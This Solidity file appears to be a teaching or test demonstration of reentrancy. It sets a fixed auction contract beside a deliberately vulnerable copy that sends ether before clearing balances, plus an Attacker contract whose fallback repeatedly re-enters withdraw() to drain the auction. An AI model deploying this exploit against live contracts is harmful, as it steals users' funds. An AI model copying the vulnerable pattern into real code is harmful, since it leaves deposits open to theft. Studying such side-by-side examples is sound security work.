// SPDX-License-Identifier: GPL-3.0
pragma solidity ^0.8.28;

contract SecureAuction {
    address public seller;
    uint256 public endTime;
    mapping(address => uint256) public bids;
    address public highestBidder;
    uint256 public highestBid;
    bool public auctionEnded;

    event BidPlaced(address indexed bidder, uint256 amount);
    event AuctionEnded(address winner, uint256 amount);
    event Withdrawal(address indexed bidder, uint256 amount);
    event ProceedsClaimed(address indexed seller, uint256 amount);

    constructor(address _seller, uint256 duration) {
        require(_seller != address(0), "Invalid seller");
        require(duration > 0, "Duration must be greater than 0");

        seller = _seller;
        endTime = block.timestamp + duration;
    }

    function placeBid() external payable {
        require(!auctionEnded && block.timestamp < endTime, "Auction already ended");
        require(msg.value > 0, "Bid must be greater than 0");

        bids[msg.sender] += msg.value;

        if (bids[msg.sender] > highestBid) {
            highestBidder = msg.sender;
            highestBid = bids[msg.sender];
        }

        emit BidPlaced(msg.sender, msg.value);
    }

    function endAuction() external {
        require(!auctionEnded, "Auction already ended");
        require(block.timestamp >= endTime, "Auction still running");
        require(highestBidder != address(0), "No bids placed");

        auctionEnded = true;

        emit AuctionEnded(highestBidder, highestBid);
    }

    function withdraw() external {
        require(auctionEnded, "Auction not ended yet");
        require(msg.sender != highestBidder, "Winner cannot withdraw");

        uint256 refundAmount = bids[msg.sender];
        require(refundAmount > 0, "No funds to withdraw");
        bids[msg.sender] = 0;
        (bool success,) = msg.sender.call{value: refundAmount}("");

        require(success, "Withdrawal failed");

        emit Withdrawal(msg.sender, refundAmount);
    }

    function claimProceeds() external {
        require(auctionEnded, "Auction not ended yet");
        require(msg.sender == seller, "Only seller can claim");
        require(highestBid > 0, "Already claimed");

        uint256 proceeds = highestBid;
        highestBid = 0; // Prevent re-entrancy

        (bool success,) = msg.sender.call{value: proceeds}("");
        require(success, "Claim failed");

        emit ProceedsClaimed(msg.sender, proceeds);
    }

    function getContractBalance() external view returns (uint256) {
        return address(this).balance;
    }
}

contract VulnerableAuction {
    address public seller;
    uint256 public endTime;
    mapping(address => uint256) public bids;
    address public highestBidder;
    uint256 public highestBid;
    bool public auctionEnded;

    event BidPlaced(address indexed bidder, uint256 amount);
    event AuctionEnded(address winner, uint256 amount);
    event Withdrawal(address indexed bidder, uint256 amount);
    event ProceedsClaimed(address indexed seller, uint256 amount);

    constructor(address _seller, uint256 duration) {
        require(_seller != address(0), "Invalid seller");
        require(duration > 0, "Duration must be greater than 0");

        seller = _seller;
        endTime = block.timestamp + duration;
    }

    function placeBid() external payable {
        require(!auctionEnded && block.timestamp < endTime, "Auction already ended");
        require(msg.value > 0, "Bid must be greater than 0");

        bids[msg.sender] += msg.value;

        if (bids[msg.sender] > highestBid) {
            highestBidder = msg.sender;
            highestBid = bids[msg.sender];
        }

        emit BidPlaced(msg.sender, msg.value);
    }

    function endAuction() external {
        require(!auctionEnded, "Auction already ended");
        require(block.timestamp >= endTime, "Auction still running");
        require(highestBidder != address(0), "No bids placed");

        auctionEnded = true;

        emit AuctionEnded(highestBidder, highestBid);
    }

    function withdraw() external {
        require(auctionEnded, "Auction not ended yet");
        require(msg.sender != highestBidder, "Winner cannot withdraw");

        uint256 refundAmount = bids[msg.sender];
        require(refundAmount > 0, "No funds to withdraw");

        (bool success,) = msg.sender.call{value: refundAmount}("");
        bids[msg.sender] = 0;
        require(success, "Withdrawal failed");

        emit Withdrawal(msg.sender, refundAmount);
    }

    function claimProceeds() external {
        require(auctionEnded, "Auction not ended yet");
        require(msg.sender == seller, "Only seller can claim");
        require(highestBid > 0, "Already claimed");

        uint256 proceeds = highestBid;

        (bool success,) = msg.sender.call{value: proceeds}("");
        highestBid = 0;
        require(success, "Claim failed");

        emit ProceedsClaimed(msg.sender, proceeds);
    }

    function getContractBalance() external view returns (uint256) {
        return address(this).balance;
    }

    function bidInfo(address sender) external view returns (uint256) {
        return bids[sender];
    }
}

interface IAuction {
    function bidInfo(address) external returns (uint256);
}

contract Attacker {
    IAuction auction;

    constructor(address auctionAddress) {
        auction = IAuction(auctionAddress);
    }

    function bid() external payable {
        (bool success,) = address(auction).call{value: msg.value}(abi.encodeWithSignature("placeBid()"));
        require(success);
    }

    function attack() external payable {
        (bool success,) = address(auction).call(abi.encodeWithSignature("withdraw()"));
        require(success, "Attack failed");
    }

    fallback() external payable {
        if (msg.value > 0) {
            uint256 bidInfo = auction.bidInfo(address(this));
            uint256 getBackValue = bidInfo / 5;
            if (address(auction).balance >= getBackValue) {
                (bool success,) = address(auction).call(abi.encodeWithSignature("withdraw()"));
                require(success);
            }
        }
    }
}
